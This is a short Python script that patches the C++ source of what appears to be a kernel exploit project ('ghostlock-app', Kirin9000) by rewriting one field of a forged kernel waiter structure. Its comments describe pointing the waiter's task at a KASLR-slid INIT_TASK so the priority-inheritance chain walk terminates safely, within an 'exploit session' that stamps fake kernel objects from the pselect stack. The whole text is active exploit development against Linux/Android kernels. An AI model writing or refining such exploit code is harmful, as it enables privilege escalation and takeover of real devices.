p = r'E:\Kirin9000-43499\ghostlock-app\src\core\route\select_stack_route.cpp'
s = open(p, encoding='utf-8').read()

old = """                /* Temporary liveness probe: GLK_POISON makes waiter->task a
                 * wild pointer, so a panic proves the PI walk really runs on
                 * the waiter we stamped from the pselect stack. */
                {8, (std::getenv("GLK_POISON") != nullptr
                        ? 0xdead0000dead0000ULL
                        : (session::g_exploit_session.heap.current.fake_task)),
                 "task"},"""

new = """                /* L3 of the staged plan: the stamped waiter points at
                 * INIT_TASK, not at a page-resident fake task.  The chain's
                 * next hop then runs on real task_struct memory, where
                 * pi_blocked_on == 0 terminates the walk, so none of the
                 * fake task's scheduler fields ever get dereferenced.
                 * GLK_POISON still poisons it to prove the stamp is live. */
                {8, (std::getenv("GLK_POISON") != nullptr
                        ? 0xdead0000dead0000ULL
                        : ghostlock::profile::slide_init_task()),
                 "task"},"""

assert old in s
s = s.replace(old, new, 1)
open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('stamped waiter -> task = INIT_TASK')
